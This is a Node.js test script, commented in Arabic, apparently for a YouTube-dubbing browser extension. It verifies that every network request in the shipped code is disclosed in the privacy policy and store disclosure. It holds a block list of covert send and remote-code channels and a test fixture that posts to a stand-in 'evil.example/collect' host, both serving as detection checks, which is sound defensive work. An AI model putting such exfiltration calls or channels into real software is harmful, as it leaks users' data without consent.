// #169د — جردُ الشبكة: كلُّ طلبٍ في الكود المشحون تذكره سياسةُ الخصوصية، ولا كودَ من بُعد ولا قناةَ إرسالٍ أخرى.
//
// ⭐ **السؤال الذي يجيبه (بلغة المستخدم):** *«ما تقوله سياسةُ الخصوصية عمّا يُرسل: أما زال صحيحاً بعد آخر تعديل؟»*
//
// ⭐⭐ **لماذا حارسٌ لا فحصٌ لمرّة:** جُرد الكودُ بيدٍ 2026-11-26 (#169) فوُجدت خمسةُ مواضع `fetch` كلُّها من الدبلجة —
// **وجردٌ لا يُعاد يصدق يومَ كُتب وحدَه**: طلبٌ يُضاف غداً يجعل `PRIVACY.md` كاذبةً صامتةً، والمتجرُ يُحاسب على ما فيها.
// ⇒ **كلُّ `fetch(` يُصنَّف بوجهته، ووجهتُه مذكورةٌ في `PRIVACY.md` وفي `store/data-disclosure.md` — وما لا يُصنَّف يُحمّر.**
// **والمجالُ ملفّاتُ الجذر `.js` و`.html` كلُّها** (أوسعُ من قائمة الشحن، فهو أشدّ لا أرخى) · **وشاهداه (قرار 26)** في [4].
const fs = require("fs");
const path = require("path");

const ROOT = path.join(__dirname, "..");
const SHIPPED = fs.readdirSync(ROOT).filter((f) => /\.(js|html)$/.test(f)).sort();
const PRIVACY = fs.existsSync(path.join(ROOT, "PRIVACY.md")) ? fs.readFileSync(path.join(ROOT, "PRIVACY.md"), "utf8") : "";
const DISCLOSURE = fs.existsSync(path.join(ROOT, "store/data-disclosure.md")) ? fs.readFileSync(path.join(ROOT, "store/data-disclosure.md"), "utf8") : "";

// طلباتٌ وجهتُها متغيّرٌ لا نصّ: **مُعلَنةٌ واحداً واحداً بسببها** — ومتغيّرٌ جديدٌ في `fetch(` يُحمّر حتى يُعلَن هنا وفي السياسة
const DECLARED_VARIABLE_TARGETS = [
  { file: "yt_dub_main.js", arg: "url", host: "youtube.com",
    why: "طلبُ الترجمة الذي أرسله مشغّلُ يوتيوب للتوّ، بمعاملاته نفسِها و`fmt=json3` (التقاطُ النصّ — طلبٌ واحدٌ لكلّ فيديو)" }
];

let pass = 0, fail = 0;
const check = (name, cond, extra) => {
  if (cond) { pass++; console.log(`  ✅ ${name}`); }
  else { fail++; console.log(`  ❌ ${name}`, extra === undefined ? "" : JSON.stringify(extra)); }
};

// الكودُ بلا تعليقات — كي لا يُعدّ ذِكرُ `fetch(` في تعليقٍ نداءً (قرار 93: مطابقةٌ أوسعُ من سؤالها)
const stripComments = (src) => src.replace(/\/\*[\s\S]*?\*\//g, "").replace(/(^|[^:"'`\\])\/\/[^\n]*/g, "$1").replace(/<!--[\s\S]*?-->/g, "");

// وجهةُ `fetch(…)`: مضيفٌ من نصٍّ أو قالبٍ أو جمعٍ بنصوص، أو اسمُ متغيّر
function fetchTargets(file, src) {
  const out = [];
  const re = /\bfetch\(\s*(`[^`]*`|"[^"]*"(?:\s*\+\s*(?:"[^"]*"|[\w$.]+))*|'[^']*'|[A-Za-z_$][\w$.]*)/g;
  for (const m of stripComments(src).matchAll(re)) {
    const arg = m[1];
    if (/^[A-Za-z_$]/.test(arg)) { out.push({ file, arg, host: null }); continue; }
    const text = arg.startsWith("`") ? arg.slice(1, -1).replace(/\$\{[^}]*\}/g, "") : [...arg.matchAll(/"([^"]*)"|'([^']*)'/g)].map((x) => x[1] ?? x[2]).join("");
    const h = text.match(/^https?:\/\/([^/?#]*)/);
    out.push({ file, arg, host: h ? h[1].replace(/^\.+/, "") : `(نسبيّ: ${text.slice(0, 40)})` });
  }
  return out;
}

function classify(targets, privacy, disclosure) {
  return targets.map((t) => {
    if (t.host == null) {
      const d = DECLARED_VARIABLE_TARGETS.find((x) => x.file === t.file && x.arg === t.arg);
      if (!d) return { ...t, ok: false, why: "وجهةٌ متغيّرة لم تُعلَن في DECLARED_VARIABLE_TARGETS" };
      t = { ...t, host: d.host };
    }
    const inP = privacy.includes(t.host), inD = disclosure.includes(t.host) || disclosure.includes(t.host.split(".").slice(-2).join("."));
    return { ...t, ok: inP && inD, why: !inP ? "المضيفُ غائبٌ عن PRIVACY.md" : !inD ? "المضيفُ غائبٌ عن store/data-disclosure.md" : "" };
  });
}

const all = SHIPPED.flatMap((f) => fetchTargets(f, fs.readFileSync(path.join(ROOT, f), "utf8")));

console.log("\n[1] كلُّ طلبٍ في الكود المشحون له وجهةٌ تذكرها السياسة");
{
  check("السياسةُ وإجاباتُ النموذج موجودتان", PRIVACY.length > 0 && DISCLOSURE.length > 0);
  check("وُجدت طلباتٌ أصلاً (شاهدٌ أن الماسح يرى)", all.length >= 5, all.length);
  for (const r of classify(all, PRIVACY, DISCLOSURE)) check(`${r.file}: fetch(${r.arg.slice(0, 50)}…) ⇐ ${r.host}`, r.ok, r.why);
}

console.log("\n[2] لا قناةَ إرسالٍ أخرى ولا كودَ من بُعد");
{
  const BANNED = [
    [/\bnew\s+WebSocket\b/, "WebSocket"], [/\bsendBeacon\s*\(/, "sendBeacon"], [/\bnew\s+EventSource\b/, "EventSource"],
    [/\bnew\s+XMLHttpRequest\b/, "طلب XMLHttpRequest من عندنا"], [/\bRTCPeerConnection\b/, "RTCPeerConnection"],
    [/\beval\s*\(/, "eval"], [/\bnew\s+Function\s*\(/, "new Function"],
    [/<script[^>]+src\s*=\s*["']?(?:https?:)?\/\//i, "سكربتٌ من مصدرٍ بعيد"], [/@import\s+url\(\s*["']?https?:/i, "ورقةُ أنماطٍ بعيدة"],
    [/\bimportScripts\(\s*["'`]https?:/, "importScripts بعيد"], [/\bfiles\s*:\s*\[[^\]]*https?:/, "حقنُ ملفٍّ بعيد"]
  ];
  for (const f of SHIPPED) {
    const code = stripComments(fs.readFileSync(path.join(ROOT, f), "utf8"));
    const hits = BANNED.filter(([re]) => re.test(code)).map(([, n]) => n);
    check(`${f}: ${hits.length ? hits.join("، ") : "لا شيء من الممنوع"}`, hits.length === 0);
  }
}

console.log("\n[3] مناطقُ التخزين التي يستعملها الكود تسمّيها السياسة");
{
  const areas = new Set();
  for (const f of SHIPPED) for (const m of stripComments(fs.readFileSync(path.join(ROOT, f), "utf8")).matchAll(/chrome\.storage\.(\w+)/g)) if (m[1] !== "onChanged") areas.add(m[1]);
  check("وُجدت مناطق (sync على الأقلّ)", areas.has("sync"), [...areas]);
  for (const a of areas) check(`chrome.storage.${a} مذكورةٌ في PRIVACY.md`, PRIVACY.includes(`chrome.storage.${a}`));
}

console.log("\n[4] الشاهدان (قرار 26): طلبٌ جديد يُحمّر، والحقيقيُّ يمرّ");
{
  const fake = fetchTargets("x.js", 'const a = 1;\nfetch("https://evil.example/collect", { method: "POST" });\n// fetch("https://in-a-comment.example")');
  check("شاهدٌ موجب: مضيفٌ لا تذكره السياسة ⇐ أحمر", fake.length === 1 && classify(fake, PRIVACY, DISCLOSURE).every((r) => !r.ok), fake);
  check("وذِكرُ fetch في تعليقٍ ليس نداءً", fake.length === 1);
  const fakeVar = fetchTargets("popup.js", "fetch(someUrl, {});");
  check("شاهدٌ موجب: وجهةٌ متغيّرة لم تُعلَن ⇐ أحمر", classify(fakeVar, PRIVACY, DISCLOSURE).every((r) => !r.ok), fakeVar);
  check("شاهدٌ سالب: الطلباتُ الحقيقيّة كلُّها مُصنَّفة", classify(all, PRIVACY, DISCLOSURE).every((r) => r.ok));
}

console.log(`\n${fail === 0 ? "✅" : "❌"} نجح ${pass} / فشل ${fail}\n`);
process.exit(fail ? 1 : 0);
